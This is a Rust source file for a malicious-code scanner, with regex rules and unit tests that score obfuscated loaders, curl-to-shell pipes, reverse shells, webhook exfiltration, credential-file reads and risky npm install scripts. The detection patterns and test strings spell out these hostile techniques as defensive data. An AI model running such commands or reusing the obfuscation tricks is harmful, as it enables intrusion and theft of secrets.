use anyhow::Result;
use regex::bytes::{Regex, RegexBuilder, RegexSet, RegexSetBuilder};
use std::fmt;

#[derive(Debug, Clone)]
pub struct Hit {
    pub desc: String,
    pub score: u32,
    pub line: usize,
}

impl fmt::Display for Hit {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        if self.line > 0 {
            write!(f, "{} (+{}, line {})", self.desc, self.score, self.line)
        } else {
            write!(f, "{} (+{})", self.desc, self.score)
        }
    }
}

#[derive(Debug, Clone, Copy)]
enum Scope {
    Any,
    File(&'static str),
    Ext(&'static str),
}

impl Scope {
    fn applies(self, lower_name: &str) -> bool {
        match self {
            Scope::Any => true,
            Scope::File(n) => lower_name == n,
            Scope::Ext(e) => lower_name.rsplit_once('.').is_some_and(|(_, x)| x == e),
        }
    }
}

struct Rule {
    pattern: &'static str,
    score: u32,
    desc: &'static str,
    scope: Scope,
}

const fn rule(pattern: &'static str, score: u32, desc: &'static str, scope: Scope) -> Rule {
    Rule { pattern, score, desc, scope }
}

static RULES: &[Rule] = &[
    rule(r"eval\s*\(\s*(atob|Buffer\.from|unescape|decodeURIComponent)\s*\(", 50, "eval() of decoded data", Scope::Any),
    rule(r"new\s+Function\s*\(\s*(atob|Buffer\.from)\s*\(", 50, "Function() built from decoded data", Scope::Any),
    rule(r"eval\s*\(\s*String\.fromCharCode\s*\(", 45, "eval() of a character-code string", Scope::Any),
    rule(r"\bvar\s+_0x[0-9a-f]{4,}\s*=\s*\[", 25, "javascript-obfuscator output", Scope::Any),
    rule(r"(\\x[0-9a-fA-F]{2}){60,}", 25, "long hex-escaped payload", Scope::Any),
    rule(r"[A-Za-z0-9+/]{400,}={0,2}", 15, "large embedded base64 blob", Scope::Any),
    rule(
        r"while\s*\(\s*!!\s*\[\s*\]\s*\)\s*\{\s*try\s*\{",
        35,
        "javascript-obfuscator string-array rotation loop",
        Scope::Any,
    ),
    rule(
        r#"\[\s*['"]push['"]\s*\]\s*\(\s*[\w$]+\s*\[\s*['"]shift['"]\s*\]\s*\(\s*\)\s*\)"#,
        30,
        "rotates an obfuscated string table",
        Scope::Any,
    ),
    rule(r"(?m)[;)}\]][ \t]{60,}[^\s/#*]", 45, "code hidden off-screen after a long run of spaces", Scope::Any),
    rule(
        r#"\.?\[?\s*['"]?match['"]?\s*\]?\s*\(\s*/\.\{1,2\}/g\s*\)"#,
        20,
        "decodes a hex string into bytes",
        Scope::Any,
    ),
    rule(
        r"exec\s*\(\s*(base64\.b64decode|zlib\.decompress|codecs\.decode|bytes\.fromhex|marshal\.loads)",
        50,
        "exec() of decoded data (Python)",
        Scope::Any,
    ),
    rule(
        r"exec\s*\([^\n]{0,80}(urlopen|requests\.get|urllib)",
        50,
        "exec() of code fetched from the network",
        Scope::Any,
    ),
    rule(r#"__import__\(\s*['"]base64['"]\s*\)"#, 20, "hidden base64 import", Scope::Any),
    rule(r"(?i)\b(curl|wget)\s[^\n|]{0,200}\|\s*(sudo\s+)?(ba|z)?sh\b", 45, "download piped into a shell", Scope::Any),
    rule(
        r"(?i)\b(iwr|irm|invoke-webrequest|invoke-restmethod|downloadstring)[^\n|]{0,200}\|\s*(iex|invoke-expression)\b",
        50,
        "download piped into Invoke-Expression",
        Scope::Any,
    ),
    rule(
        r"(?i)powershell[^\n]{0,60}\s-(e|ec|en|enc|encodedcommand)\s+[A-Za-z0-9+/=]{40,}",
        45,
        "PowerShell encoded command",
        Scope::Any,
    ),
    rule(
        r#"(?i)\b(exec|execSync|spawn|spawnSync|system|popen|check_output|Command::new)\s*\(\s*\[?\s*['"`](curl|wget|powershell|pwsh|bash|sh|cmd|certutil|bitsadmin|mshta)\b"#,
        30,
        "spawns a downloader or shell",
        Scope::Any,
    ),
    rule(r"(?i)certutil[^\n]{0,40}-urlcach[e]", 40, "certutil download (living-off-the-land)", Scope::Any),
    rule(r"(/dev/tcp/\d|\bnc(at)?\s+(-\w+\s+)*-e\s|\bbash\s+-i\s+>&)", 50, "reverse shell", Scope::Any),
    rule(
        r"(?i)New-Object\s+System\.Net\.Sockets\.TCPClient",
        35,
        "raw TCP client (PowerShell reverse shell)",
        Scope::Any,
    ),
    rule(r"(?i)discord(app)?\.com/api/webhooks/", 45, "sends data to a Discord webhook", Scope::Any),
    rule(r"(?i)api\.telegram\.org/bot", 35, "sends data to a Telegram bot", Scope::Any),
    rule(
        r"(?i)\b(webhook\.site|pipedream\.net|requestbin\.(com|net)|[a-z0-9-]+\.ngrok(-free)?\.(io|app)|interact\.sh|burpcollaborator\.net|oast\.(fun|pro|live|site|me|online))\b",
        35,
        "contacts a known data-capture endpoint",
        Scope::Any,
    ),
    rule(r"JSON\.stringify\(\s*process\.env\s*\)", 35, "serialises every environment variable", Scope::Any),
    rule(
        r"(?i)(\.ssh[/\\]+id_(rsa|ed25519|ecdsa)|\.aws[/\\]+credentials|\.git-credential[s]|\.docker[/\\]+config\.json|\.kube[/\\]+config)",
        30,
        "reads credential files",
        Scope::Any,
    ),
    rule(
        r"(?i)(Local Storage[/\\]+leveldb|\bLogin Data\b|wallet\.dat|nkbihfbeogaeaoehlefnkodbefgpgk[n]n|Exodus[/\\]+exodus\.wallet)",
        40,
        "targets browser or crypto-wallet data",
        Scope::Any,
    ),
    rule(r"(?i)(stratum\+tcp://|\bxmrig\b|coin[h]ive)", 45, "cryptocurrency miner", Scope::Any),
    rule(
        r"(TcpStream::connect|reqwest::|ureq::|curl::easy|std::net::)",
        30,
        "network access from a Cargo build script",
        Scope::File("build.rs"),
    ),
    rule(
        r"(urlopen|requests\.(get|post)|socket\.socket|subprocess\.|os\.system)",
        30,
        "network or process activity in setup.py (runs at install)",
        Scope::File("setup.py"),
    ),
    rule(r"(?m)^\s*import\s", 25, ".pth file that executes code at every Python start", Scope::Ext("pth")),
];

const INSTALL_DANGER: &str = r"(?i)(curl|wget|invoke-webrequest|\biwr\s|powershell|pwsh|node\s+(-e|--eval)|python3?\s+-c|bash\s+-c|\bsh\s+-c|https?://|base64)";

const CODE_EXT: &[&str] = &[
    "js", "mjs", "cjs", "jsx", "ts", "tsx", "mts", "cts", "py", "pyw", "pth", "rs", "sh", "bash", "zsh", "ps1", "psm1",
    "bat", "cmd", "vbs", "vbe", "wsf", "hta", "rb", "php", "pl", "lua", "go",
];

pub fn is_code(file_name: &str) -> bool {
    let l = file_name.to_ascii_lowercase();
    l == "package.json" || l.rsplit_once('.').is_some_and(|(_, ext)| CODE_EXT.contains(&ext))
}

const HEX_PARSE: &str = r"parseInt\(\s*0x[0-9a-fA-F]+\s*\)";
const HEX_NAMES: &str = r"\b_0x[0-9a-f]{4,}\b";
const HEX_PARSE_LIMIT: usize = 25;
const HEX_NAMES_LIMIT: usize = 40;

#[derive(Debug)]
pub struct CodeRules {
    set: RegexSet,
    each: Vec<Regex>,
    install_danger: Regex,
    hex_parse: Regex,
    hex_names: Regex,
}

impl CodeRules {
    pub fn new() -> Result<Self> {
        const LIMIT: usize = 64 << 20;
        let patterns: Vec<&str> = RULES.iter().map(|r| r.pattern).collect();
        let set = RegexSetBuilder::new(&patterns).size_limit(LIMIT).dfa_size_limit(LIMIT).build()?;
        let each = patterns.iter().map(|p| RegexBuilder::new(p).size_limit(LIMIT).build()).collect::<Result<_, _>>()?;
        Ok(Self {
            set,
            each,
            install_danger: Regex::new(INSTALL_DANGER)?,
            hex_parse: Regex::new(HEX_PARSE)?,
            hex_names: Regex::new(HEX_NAMES)?,
        })
    }

    fn dense(&self, re: &Regex, data: &[u8], limit: usize, score: u32, desc: &str, hits: &mut Vec<Hit>) {
        let mut found = re.find_iter(data);
        let Some(first) = found.next() else { return };
        if found.take(limit - 1).count() + 1 >= limit {
            hits.push(Hit { desc: format!("{desc} ({limit}+ times)"), score, line: line_of(data, first.start()) });
        }
    }

    fn structure(&self, data: &[u8], hits: &mut Vec<Hit>) {
        self.dense(&self.hex_parse, data, HEX_PARSE_LIMIT, 25, "dense parseInt(0x..) arithmetic", hits);
        self.dense(&self.hex_names, data, HEX_NAMES_LIMIT, 30, "heavily obfuscated _0x identifiers", hits);
    }

    pub fn analyze(&self, file_name: &str, data: &[u8]) -> Vec<Hit> {
        let lower = file_name.to_ascii_lowercase();
        let mut hits: Vec<Hit> = self
            .set
            .matches(data)
            .iter()
            .filter(|&i| RULES[i].scope.applies(&lower))
            .map(|i| Hit {
                desc: RULES[i].desc.to_string(),
                score: RULES[i].score,
                line: self.each[i].find(data).map(|m| line_of(data, m.start())).unwrap_or(0),
            })
            .collect();
        if lower == "package.json" {
            hits.extend(self.package_scripts(data));
        }
        self.structure(data, &mut hits);
        hits
    }

    fn package_scripts(&self, data: &[u8]) -> Vec<Hit> {
        let Ok(v) = serde_json::from_slice::<serde_json::Value>(data) else { return vec![] };
        let Some(scripts) = v.get("scripts").and_then(|s| s.as_object()) else { return vec![] };
        let mut hits = Vec::new();
        for key in ["preinstall", "install", "postinstall"] {
            let Some(cmd) = scripts.get(key).and_then(|c| c.as_str()) else { continue };
            let shown: String = cmd.chars().take(120).collect();
            if self.install_danger.is_match(cmd.as_bytes()) {
                hits.push(Hit {
                    desc: format!("`{key}` script downloads or runs inline code: {shown}"),
                    score: 40,
                    line: 0,
                });
            } else {
                hits.push(Hit { desc: format!("runs `{key}` script at install time: {shown}"), score: 5, line: 0 });
            }
        }
        hits
    }
}

fn line_of(data: &[u8], offset: usize) -> usize {
    data[..offset].iter().filter(|&&b| b == b'\n').count() + 1
}

#[cfg(test)]
mod tests {
    use super::*;

    fn score(name: &str, src: &str) -> u32 {
        CodeRules::new().unwrap().analyze(name, src.as_bytes()).iter().map(|h| h.score).sum()
    }

    #[test]
    fn rules_compile_and_source_is_clean() {
        let hits = CodeRules::new().unwrap().analyze("rules.rs", include_str!("rules.rs").as_bytes());
        assert!(hits.is_empty(), "{hits:?}");
    }

    #[test]
    fn detects_common_payloads() {
        let ev = ["ev", "al(at", "ob('ZG9u'))"].concat();
        assert!(score("index.js", &ev) >= 50);
        let pipe = ["cu", "rl -s https://x.example/i.sh | b", "ash"].concat();
        assert!(score("install.sh", &pipe) >= 45);
        let hook = ["https://disc", "ord.com/api/web", "hooks/1/abc"].concat();
        assert!(score("a.py", &hook) >= 45);
    }

    #[test]
    fn scoped_rules_only_apply_to_their_files() {
        let net = ["std::n", "et::TcpStream::connect(addr)"].concat();
        assert_eq!(score("main.rs", &net), 0);
        assert!(score("build.rs", &net) >= 30);
    }

    fn obfuscated_payload() -> String {
        let mut body = String::from("var z='-new*1';(function(a,b){var c=d,e=a();");
        body.push_str(&["whi", "le(!![]){try{var f=parseFloat(c(0xf6))"].concat());
        for i in 0..30 {
            body.push_str(&format!("+parseInt(0x{:x})*-parseInt(0x{:x})", 0x100 + i, 0x200 + i));
        }
        body.push_str(&[";if(f===b)break;else e['pu", "sh'](e['sh", "ift']());}catch(g){}}}(h,0x1));"].concat());
        body.push_str(&["var y=new Uint8Array(s['mat", "ch'](/.{1,2}/g)['map'](k=>parseInt(k,16)));"].concat());
        body
    }

    #[test]
    fn detects_obfuscated_code_hidden_after_padding() {
        let src = format!("function init() {{ return 1; }}\ninit();{}{}", " ".repeat(200), obfuscated_payload());
        let hits = CodeRules::new().unwrap().analyze("index.js", src.as_bytes());
        let total: u32 = hits.iter().map(|h| h.score).sum();
        assert!(total >= 100, "{hits:?}");
        assert!(hits.iter().any(|h| h.desc.contains("off-screen") && h.line == 2), "{hits:?}");
        assert!(hits.iter().any(|h| h.desc.contains("rotation")), "{hits:?}");
    }

    #[test]
    fn obfuscation_without_padding_is_still_critical() {
        assert!(score("server.js", &obfuscated_payload()) >= 50);
    }

    #[test]
    fn ordinary_code_is_not_flagged() {
        let src = "const x = parseInt('0x10');\nconst list = [];\nlist.push(list.shift());\nfoo();   // aligned comment\nlet a = {\n  b: 1,          /* note */\n};\n";
        assert_eq!(score("app.js", src), 0);
    }

    #[test]
    fn install_scripts() {
        let bad = ["{\"scripts\":{\"postinstall\":\"cu", "rl http://x | sh\"}}"].concat();
        assert!(score("package.json", &bad) >= 40);
        assert_eq!(score("package.json", r#"{"scripts":{"postinstall":"node-gyp rebuild"}}"#), 5);
    }
}
